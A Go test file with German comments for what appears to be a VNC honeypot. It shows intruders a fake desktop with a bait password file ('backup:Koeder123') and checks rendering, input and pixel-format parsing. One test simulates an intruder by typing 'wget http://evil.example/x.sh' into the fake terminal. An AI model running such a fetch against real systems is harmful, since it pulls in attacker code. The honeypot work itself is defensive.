package vncdesk

import (
	"image"
	"image/color"
	"image/draw"
	"image/png"
	"os"
	"path/filepath"
	"sort"
	"strconv"
	"strings"
	"testing"
	"time"
)

var t0 = time.Date(2026, 12, 3, 13, 37, 0, 0, time.UTC)

func newTest(t *testing.T) *Desktop {
	t.Helper()
	if err := Load(); err != nil {
		t.Fatal(err)
	}
	return New(Options{Host: "nas-backup01", BaitUser: "backup", BaitPass: "Koeder123"}, t0)
}

// snap schreibt den Bildschirm als PNG, wenn VNCDESK_PNG auf einen Ordner zeigt
// (zum Anschauen beim Entwickeln).
func snap(t *testing.T, d *Desktop, name string) {
	dir := os.Getenv("VNCDESK_PNG")
	if dir == "" {
		return
	}
	f, err := os.Create(filepath.Join(dir, name+".png"))
	if err != nil {
		t.Fatal(err)
	}
	defer f.Close()
	png.Encode(f, d.Render(screen))
}

func TestAssetsLoad(t *testing.T) {
	newTest(t)
	if len(assets.memes) < 2 {
		t.Fatalf("nur %d Memes", len(assets.memes))
	}
	for _, s := range []string{"Software Updater", "≈ 2 cups", "„Meme Mantis“", "— Text Editor", "Nicht öffnen"} {
		for _, r := range s {
			if _, ok := assets.sans.index[r]; !ok {
				t.Errorf("Zeichen %q fehlt im Atlas", r)
			}
		}
	}
}

func TestClickFlow(t *testing.T) {
	d := newTest(t)
	snap(t, d, "01-start")
	if len(d.wins) != 1 || d.wins[0].id != "updater" {
		t.Fatalf("Start: %v", d.wins)
	}
	// „Install Now“ im Updater
	u := d.wins[0].r
	if got := d.Click(u.Max.X-20, u.Max.Y-20); !strings.Contains(got, "Install Now") {
		t.Fatalf("Klick auf Install Now: %q", got)
	}
	if d.find("installing") < 0 || d.find("updater") >= 0 {
		t.Fatal("Installationsfenster fehlt")
	}
	// Dock: Terminal, dann tippen
	term := dockItems()[2]
	if got := d.Click(term.r.Min.X+5, term.r.Min.Y+5); got != "Terminal" {
		t.Fatalf("Dock: %q", got)
	}
	for _, r := range "cat passwords_FINAL_v3.txt" {
		d.Key(uint32(r))
	}
	line, ok := d.Key(ksReturn)
	if !ok || line != "cat passwords_FINAL_v3.txt" {
		t.Fatalf("Zeile %q %v", line, ok)
	}
	if last := d.lines[len(d.lines)-1]; last != "backup:Koeder123" {
		t.Fatalf("Köder fehlt: %q", last)
	}
	for _, r := range "wget http://evil.example/x.sh" {
		d.Key(uint32(r))
	}
	d.Key(ksReturn)
	snap(t, d, "02-terminal")
	// Memes über das Desktop-Icon, dann weiterblättern
	memes := desktopItems()[3]
	d.Click(memes.r.Min.X+50, memes.r.Min.Y+10)
	w := d.wins[len(d.wins)-1]
	if w.id != "memes" {
		t.Fatalf("oben liegt %q", w.id)
	}
	if got := d.Click(w.r.Max.X-30, w.r.Max.Y-20); !strings.Contains(got, "Next") || d.meme != 1 {
		t.Fatalf("Next: %q meme=%d", got, d.meme)
	}
	snap(t, d, "03-memes")
	// Einstellungen: Schalter umlegen
	set := dockItems()[4]
	d.Click(set.r.Min.X+5, set.r.Min.Y+5)
	w = d.wins[len(d.wins)-1]
	before := d.toggles[1]
	d.Click(w.r.Min.X+30, w.r.Min.Y+titleH+14+32+44+10)
	if d.toggles[1] == before || w.status == "" {
		t.Fatalf("Schalter Firewall: %v Status %q", d.toggles[1], w.status)
	}
	snap(t, d, "04-settings")
	// Schließen-Knopf
	n := len(d.wins)
	d.Click(w.r.Max.X-20, w.r.Min.Y+12)
	if len(d.wins) != n-1 {
		t.Fatal("Fenster nicht geschlossen")
	}
	// Steuer-Ordner und Browser
	st := desktopItems()[4]
	d.Click(st.r.Min.X+50, st.r.Min.Y+10)
	br := dockItems()[0]
	d.Click(br.r.Min.X+5, br.r.Min.Y+5)
	snap(t, d, "05-browser")
	if len(d.wins) > maxWins {
		t.Fatalf("%d Fenster", len(d.wins))
	}
}

func TestKeysOnlyInTerminal(t *testing.T) {
	d := newTest(t)
	if _, ok := d.Key('a'); ok || len(d.input) != 0 {
		t.Fatal("Taste ohne Terminal angenommen")
	}
	d.open("terminal")
	for i := 0; i < maxInput+50; i++ {
		d.Key('x')
	}
	if len(d.input) != maxInput {
		t.Fatalf("Eingabe %d Zeichen", len(d.input))
	}
	d.Key(0x1000041) // Unicode-Keysym: ignoriert
	d.Key(ksBackSpace)
	if len(d.input) != maxInput-1 {
		t.Fatal("Backspace")
	}
	d.Key(ksReturn)
	for i := 0; i < maxLines*3; i++ {
		d.Key('y')
		d.Key(ksReturn)
	}
	if len(d.lines) > maxLines {
		t.Fatalf("%d Zeilen", len(d.lines))
	}
	d.Render(screen)
}

func TestDirtyStrips(t *testing.T) {
	d := newTest(t)
	rows := 0
	for {
		r, ok := d.TakeDirty(8)
		if !ok {
			break
		}
		if r.Dy() > 8 || !r.In(screen) {
			t.Fatalf("Streifen %v", r)
		}
		rows += r.Dy()
	}
	if rows < H {
		t.Fatalf("nur %d Zeilen", rows)
	}
	d.SetTime(t0) // gleiche Minute: nichts Neues
	if d.HasDirty() {
		t.Fatal("Uhr ohne Änderung neu gezeichnet")
	}
	d.SetTime(t0.Add(time.Minute))
	if r, ok := d.TakeDirty(0); !ok || r != clockR {
		t.Fatalf("Uhr: %v", r)
	}
	for i := 0; i < 50; i++ {
		d.mark(image.Rect(i*10, i*10, i*10+5, i*10+5))
	}
	if len(d.dirty) > maxDirty {
		t.Fatalf("%d Bereiche", len(d.dirty))
	}
}

func TestClickEverywhere(t *testing.T) {
	d := newTest(t)
	for y := -5; y < H+5; y += 7 {
		for x := -5; x < W+5; x += 9 {
			d.Click(x, y)
			if len(d.wins) > maxWins {
				t.Fatalf("%d Fenster", len(d.wins))
			}
		}
	}
	d.Render(screen)
}

func TestPixelFormat(t *testing.T) {
	pf, err := ParseFormat(DefaultFormat.Bytes())
	if err != nil || pf != DefaultFormat {
		t.Fatalf("%v %v", pf, err)
	}
	bad := [][]byte{
		nil,
		{24, 24, 0, 1, 0, 255, 0, 255, 0, 255, 16, 8, 0, 0, 0, 0}, // 24 bpp
		{32, 24, 0, 0, 0, 255, 0, 255, 0, 255, 16, 8, 0, 0, 0, 0}, // Palette
		{8, 8, 0, 1, 0, 255, 0, 255, 0, 255, 16, 8, 0, 0, 0, 0},   // passt nicht in 8 Bit
		{32, 24, 0, 1, 0, 0, 0, 255, 0, 255, 16, 8, 0, 0, 0, 0},   // Rot-Max 0
		{32, 24, 0, 1, 255, 255, 0, 255, 0, 255, 200, 8, 0, 0, 0, 0},
	}
	for i, b := range bad {
		if _, err := ParseFormat(b); err == nil {
			t.Errorf("Fall %d angenommen", i)
		}
	}
	img := image.NewRGBA(image.Rect(0, 0, 2, 1))
	copy(img.Pix, []byte{255, 0, 0, 255, 0, 0, 255, 255})
	if got := DefaultFormat.Append(nil, img); string(got) != "\x00\x00\xff\x00\xff\x00\x00\x00" {
		t.Fatalf("32 Bit: % x", got)
	}
	bgr233 := PixelFormat{BPP: 8, Depth: 8, TrueColour: true, RMax: 7, GMax: 7, BMax: 3, RShift: 0, GShift: 3, BShift: 6}
	if got := bgr233.Append(nil, img); len(got) != 2 || got[0] != 7 || got[1] != 3<<6 {
		t.Fatalf("8 Bit: % x", got)
	}
	rgb565 := PixelFormat{BPP: 16, Depth: 16, TrueColour: true, BigEndian: true, RMax: 31, GMax: 63, BMax: 31, RShift: 11, GShift: 5}
	if got := rgb565.Append(nil, img); string(got) != "\xf8\x00\x00\x1f" {
		t.Fatalf("16 Bit: % x", got)
	}
}

func FuzzParseFormat(f *testing.F) {
	f.Add(DefaultFormat.Bytes())
	f.Fuzz(func(t *testing.T, b []byte) {
		pf, err := ParseFormat(b)
		if err != nil {
			return
		}
		img := image.NewRGBA(image.Rect(0, 0, 3, 2))
		if got := pf.Append(nil, img); len(got) != 6*pf.BytesPerPixel() {
			t.Fatalf("%d Bytes", len(got))
		}
	})
}

// Jedes eigene Bild muss sich laden lassen (sonst würde es still übersprungen).
func TestUserImagesLoad(t *testing.T) {
	newTest(t)
	for _, dir := range []string{"memes", "hintergrund"} {
		for _, name := range imageFiles(userFS, dir) {
			if _, err := decodeLimited(userFS, dir+"/"+name); err != nil {
				t.Errorf("%s/%s: %v", dir, name, err)
			}
		}
	}
	want := len(imageFiles(userFS, "memes"))
	if len(assets.memes) != min(want, maxMemes) {
		t.Errorf("%d von %d Memes geladen", len(assets.memes), want)
	}
	pix := 0
	for _, m := range assets.memes {
		pix += len(m.Pix)
	}
	for _, b := range assets.bases {
		pix += len(b.Pix)
	}
	t.Logf("Bildspeicher: %d Memes, %d Hintergründe, %.1f MB", len(assets.memes), len(assets.bases), float64(pix)/(1<<20))
	if n := len(imageFiles(userFS, "hintergrund")); n > 0 && len(assets.bases) != min(n, maxWallpapers) {
		t.Errorf("%d von %d Hintergründen", len(assets.bases), n)
	}
}

// Bilder zum Anschauen: alle Hintergründe und alle Memes (nur mit VNCDESK_PNG).
func TestSnapAllImages(t *testing.T) {
	if os.Getenv("VNCDESK_PNG") == "" {
		t.Skip("nur mit VNCDESK_PNG")
	}
	d := newTest(t)
	for i, b := range assets.bases {
		d.base = b
		d.dirty = nil
		snap(t, d, "bg-"+strconv.Itoa(i))
	}
	// Übersicht aller Memes (5 Spalten, halbe Größe)
	sheet := image.NewRGBA(image.Rect(0, 0, 5*memeW/2, (len(assets.memes)+4)/5*memeH/2))
	for i, m := range assets.memes {
		small := fit(m, memeW/2, memeH/2)
		at := image.Pt(i%5*memeW/2, i/5*memeH/2)
		draw.Draw(sheet, image.Rectangle{at, at.Add(small.Rect.Size())}, small, image.Point{}, draw.Src)
	}
	f, _ := os.Create(filepath.Join(os.Getenv("VNCDESK_PNG"), "memes-sheet.png"))
	png.Encode(f, sheet)
	f.Close()
	d.open("memes")
	for i := range assets.memes {
		d.meme = i
		snap(t, d, "meme-"+strconv.Itoa(i))
	}
}

func TestNaturalOrder(t *testing.T) {
	in := []string{"10.jpg", "2.jpg", "1.jpg", "B.png", "a.png", "img10.png", "img9.png", "15.jpg"}
	sort.Slice(in, func(i, j int) bool { return naturalLess(in[i], in[j]) })
	if got := strings.Join(in, " "); got != "1.jpg 2.jpg 10.jpg 15.jpg a.png B.png img9.png img10.png" {
		t.Fatal(got)
	}
	if got := strings.Join(imageFiles(userFS, "memes"), " "); !strings.HasPrefix(got, "1.jpg 2.jpg 3.jpg") {
		t.Fatalf("Memes: %s", got)
	}
}

// blitPaletted schneidet an beiden Bildern sauber ab und kopiert die richtigen Pixel.
func TestBlitPaletted(t *testing.T) {
	src := image.NewPaletted(image.Rect(0, 0, 4, 3), desktopPalette)
	for i := range src.Pix {
		src.Pix[i] = uint8(i)
	}
	for _, c := range []struct {
		dst image.Rectangle
		r   image.Rectangle
		sp  image.Point
	}{
		{image.Rect(0, 0, 10, 10), image.Rect(2, 2, 6, 5), image.Point{}},
		{image.Rect(3, 3, 5, 5), image.Rect(2, 2, 6, 5), image.Point{}},
		{image.Rect(0, 0, 10, 10), image.Rect(-2, -1, 8, 8), image.Point{}},
		{image.Rect(0, 0, 10, 10), image.Rect(0, 0, 10, 10), image.Pt(3, 2)},
		{image.Rect(0, 0, 10, 10), image.Rect(20, 20, 30, 30), image.Point{}},
	} {
		dst := image.NewRGBA(c.dst)
		blitPaletted(dst, c.r, src, c.sp)
		for y := c.dst.Min.Y; y < c.dst.Max.Y; y++ {
			for x := c.dst.Min.X; x < c.dst.Max.X; x++ {
				p := image.Pt(x, y)
				s := p.Sub(c.r.Min).Add(c.sp)
				want := color.RGBA{}
				if p.In(c.r) && s.In(src.Rect) {
					want = desktopPalette[src.ColorIndexAt(s.X, s.Y)].(color.RGBA)
				}
				if got := dst.RGBAAt(x, y); got != want {
					t.Fatalf("%+v: Pixel %v = %v, erwartet %v", c, p, got, want)
				}
			}
		}
	}
}
